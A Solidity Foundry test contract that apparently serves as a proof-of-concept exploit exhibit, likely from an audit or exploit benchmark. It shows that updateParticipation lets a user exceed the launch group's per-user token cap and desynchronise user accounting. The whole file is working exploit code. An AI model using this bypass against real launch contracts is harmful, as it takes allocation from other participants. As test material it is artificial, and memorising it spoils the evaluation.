// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_259_L00_r2 is ExhibitHarness {
    bytes32 constant GROUP_ID = keccak256("exploit-group");
    bytes32 constant PREV_ID = keccak256("prev-part");
    bytes32 constant NEW_ID = keccak256("new-part");
    bytes32 constant USER_ID = keccak256("attacker-user");
    address constant ATTACKER = address(0xA11CE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _attacker(ATTACKER);

        vm.prank(admin.addr);
        currency.transfer(ATTACKER, 1000 * 10 ** currency.decimals());

        _createGroup();

        ParticipationRequest memory req = _makeParticipateRequest();
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(ATTACKER);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();

        UpdateParticipationRequest memory ureq = _makeUpdateRequest();
        bytes memory usig = _signRequest(abi.encode(ureq));
        vm.prank(ATTACKER);
        launch.updateParticipation(ureq, usig);

        ParticipationInfo memory info = launch.getParticipationInfo(NEW_ID);
        LaunchGroupSettings memory settings = launch.getLaunchGroupSettings(GROUP_ID);
        assertGt(info.tokenAmount, settings.maxTokenAmountPerUser, "max bypass failed");
        assertLt(
            launch.getUserTokensByLaunchGroup(GROUP_ID, USER_ID),
            info.tokenAmount,
            "accounting mismatch not observed"
        );
    }

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 1000000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP_ID, address(currency), cfg, settings);
    }

    function _makeParticipateRequest() private view returns (ParticipationRequest memory) {
        return ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            launchParticipationId: PREV_ID,
            userId: USER_ID,
            userAddress: ATTACKER,
            tokenAmount: 500 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _makeUpdateRequest() private view returns (UpdateParticipationRequest memory) {
        return UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            prevLaunchParticipationId: PREV_ID,
            newLaunchParticipationId: NEW_ID,
            userId: USER_ID,
            userAddress: ATTACKER,
            tokenAmount: 100000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }
}
